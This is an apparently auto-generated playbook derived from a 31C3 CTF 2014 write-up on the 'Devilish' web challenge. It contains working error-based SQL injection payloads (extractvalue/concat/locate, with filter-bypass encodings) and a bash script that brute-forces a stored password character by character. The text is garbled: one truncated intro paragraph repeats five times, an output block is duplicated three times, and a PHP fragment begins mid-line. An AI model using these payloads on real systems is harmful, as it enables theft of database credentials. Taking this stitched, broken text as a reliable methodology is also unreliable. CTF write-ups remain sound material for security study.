# 31C3 CTF 2014: Devilish

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-254D170D3D1EF4E8`
> Repository: ctfs/write-ups-2014
> Original path: 31c3-ctf-2014/web/devilish/README.md
> Source: https://github.com/ctfs/write-ups-2014/blob/b02bcbb2737907dd0aa39c5d4df1d1e270958f54/31c3-ctf-2014/web/devilish/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `sql_injection`
**Platform:** 31 C 3 CTF 2014
**Difficulty:** 

## Description

_by boogy_ The web page reveals a nice vampire-style web page. After some research we can see that there is a SQL injection vulnerability in the PROFILE endpoint. The font used by the web page is an icon font, so you need to view the HTML source all the time to see the error message from the SQL injection. One of our team members had the idea to disable the gfx.downloadable_fonts.enabled option in Firefox through about:config. Here’s the result before changing the setting: And here is the same page after setting gfx.downloadable_fonts.enabled to false: Better, isn’t it? OK, so now we know where the injection is and we can run commands. But there’s an annoying filter that prevents us from enu

## Concept

_by boogy_ The web page reveals a nice vampire-style web page. After some research we can see that there is a SQL injection vulnerability in the PROFILE endpoint. The font used by the web page is an icon font, so you need to view the HTML source all the time to see the error message from the SQL injection. One of our team members had the idea to disable the gfx.downloadable_fonts.enabled option in Firefox through about:config. Here’s the result before changing the setting: And here is the same page after setting gfx.downloadable_fonts.enabled to false: Better, isn’t it? OK, so now we know where the injection is and we can run commands. But there’s an annoying filter that prevents us from enu

## Objective

Reproduce the documented solution for 31C3 CTF 2014: Devilish and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Write-up
- Write-up (command 2)
- Write-up (command 3)

## Tools

wget, file

## Phases

### analysis: Write-up

_by boogy_ The web page reveals a nice vampire-style web page. After some research we can see that there is a SQL injection vulnerability in the PROFILE endpoint. The font used by the web page is an icon font, so you need to view the HTML source all the time to see the error message from the SQL injection. One of our team members had the idea to disable the gfx.downloadable_fonts.enabled option in Firefox through about:config. Here’s the result before changing the setting: And here is the same p

```bash
#!/usr/bin/env bash
str='ZD456ddssd65456lksndoiNzd654sdsd'
while :; do
  a=0;
  echo "New string: $str";
  for i in {a..z}; do
    wget --quiet -O $i 'http://{target_ip}/PROFILE/55%5C/||extractvalue%283,concat%280x3a,%28select%0Blocate("'$str$i'",P4sWW0rD_0F_M3_WTF)%0Bfrom%0Busers%0Blimit%0B1,1%29%29%29--%0B'
    if grep ":1" $i; then
      str=$str$i
      a=1;
      echo "$str";
    fi;
  done;
  if [ $a==1 ]; then
    for i in {0..9}; do
      wget --quiet -O $i 'http://{target_ip}/PROFILE/55%5C/||extractvalue%283,  concat%280x3a,%28select%0Blocate("'$str$i'",  P4sWW0rD_0F_M3_WTF)%0Bfrom%0Busers%0Blimit%0B1,1%29%29%29--%0B'
      if grep ":1" $i; then
        str=$str$i
        a=1
        echo "$str";
      fi;
    done;
  fi;
  if [ $a -eq 0 ]; then
    echo "PWD:$str"
    exit;
  fi;
done;
```

**Expected:** http://{target_ip}/PROFILE/55\/||extractvalue(3,concat(0x3a,(select%0bconcat_ws(0x3a3a,id_user,Us3rN4m3)%0bfrom%0busers%0blimit%0b0,1)))--%0b
...
http://{target_ip}/PROFILE/55%5C/||extractvalue%28null,concat%280x3a,%28select%09*%09from%28select%09*%09from%09users%09as%09a%09join%09users%09as%09b%09using%28id_user,Us3rN4m3,Em4iL4dR3Szz,S4cR3dT3xT0Fm3,MyPh0N3NumB3RHAHA,Addr3Zz0F_tHi5_D3wD,CHAR_LOL%29%29as%09x%29%29%29--%0B
...
Duplicate column name 'P4sWW0rD_0F_M3_WTF'
...
http://{target_ip}/PROFILE/55%5C/||extractvalue%283,concat%280x7e,%28select%09concat_ws%280x3a,Us3rN4m3,P4sWW0rD_0F_M3_WTF%29%09from%09users%09limit%091,1%29%29%29--%09
...
XPATH syntax error: '~Dracula:ZD456ddssd65456lksndoiN'
...
Username: Dracula
Password: <REDACTED_SECRET>

### analysis: Write-up (command 2)

_by boogy_ The web page reveals a nice vampire-style web page. After some research we can see that there is a SQL injection vulnerability in the PROFILE endpoint. The font used by the web page is an icon font, so you need to view the HTML source all the time to see the error message from the SQL injection. One of our team members had the idea to disable the gfx.downloadable_fonts.enabled option in Firefox through about:config. Here’s the result before changing the setting: And here is the same p

Documented artifact:
.htaccess
conf.php
images
index.php
__WebSiteFuckingPrivateContentNotForPublic666+666
style.css

**Expected:** http://{target_ip}/PROFILE/55\/||extractvalue(3,concat(0x3a,(select%0bconcat_ws(0x3a3a,id_user,Us3rN4m3)%0bfrom%0busers%0blimit%0b0,1)))--%0b
...
http://{target_ip}/PROFILE/55%5C/||extractvalue%28null,concat%280x3a,%28select%09*%09from%28select%09*%09from%09users%09as%09a%09join%09users%09as%09b%09using%28id_user,Us3rN4m3,Em4iL4dR3Szz,S4cR3dT3xT0Fm3,MyPh0N3NumB3RHAHA,Addr3Zz0F_tHi5_D3wD,CHAR_LOL%29%29as%09x%29%29%29--%0B
...
Duplicate column name 'P4sWW0rD_0F_M3_WTF'
...
http://{target_ip}/PROFILE/55%5C/||extractvalue%283,concat%280x7e,%28select%09concat_ws%280x3a,Us3rN4m3,P4sWW0rD_0F_M3_WTF%29%09from%09users%09limit%091,1%29%29%29--%09
...
XPATH syntax error: '~Dracula:ZD456ddssd65456lksndoiN'
...
Username: Dracula
Password: <REDACTED_SECRET>

### analysis: Write-up (command 3)

_by boogy_ The web page reveals a nice vampire-style web page. After some research we can see that there is a SQL injection vulnerability in the PROFILE endpoint. The font used by the web page is an icon font, so you need to view the HTML source all the time to see the error message from the SQL injection. One of our team members had the idea to disable the gfx.downloadable_fonts.enabled option in Firefox through about:config. Here’s the result before changing the setting: And here is the same p

```php
0){
   $_SESSION=$_POST;
   header("location: ".$LINK);die();
  }else{
   $Error=1;
  }
 }
?>
```

**Expected:** http://{target_ip}/PROFILE/55\/||extractvalue(3,concat(0x3a,(select%0bconcat_ws(0x3a3a,id_user,Us3rN4m3)%0bfrom%0busers%0blimit%0b0,1)))--%0b
...
http://{target_ip}/PROFILE/55%5C/||extractvalue%28null,concat%280x3a,%28select%09*%09from%28select%09*%09from%09users%09as%09a%09join%09users%09as%09b%09using%28id_user,Us3rN4m3,Em4iL4dR3Szz,S4cR3dT3xT0Fm3,MyPh0N3NumB3RHAHA,Addr3Zz0F_tHi5_D3wD,CHAR_LOL%29%29as%09x%29%29%29--%0B
...
Duplicate column name 'P4sWW0rD_0F_M3_WTF'
...
http://{target_ip}/PROFILE/55%5C/||extractvalue%283,concat%280x7e,%28select%09concat_ws%280x3a,Us3rN4m3,P4sWW0rD_0F_M3_WTF%29%09from%09users%09limit%091,1%29%29%29--%09
...
XPATH syntax error: '~Dracula:ZD456ddssd65456lksndoiN'
...
Username: Dracula
Password: <REDACTED_SECRET>

## Source

- Repository: `ctfs/write-ups-2014`
- Path: `31c3-ctf-2014/web/devilish/README.md`
- Commit: `b02bcbb2737907dd0aa39c5d4df1d1e270958f54`
- URL: https://github.com/ctfs/write-ups-2014/blob/b02bcbb2737907dd0aa39c5d4df1d1e270958f54/31c3-ctf-2014/web/devilish/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
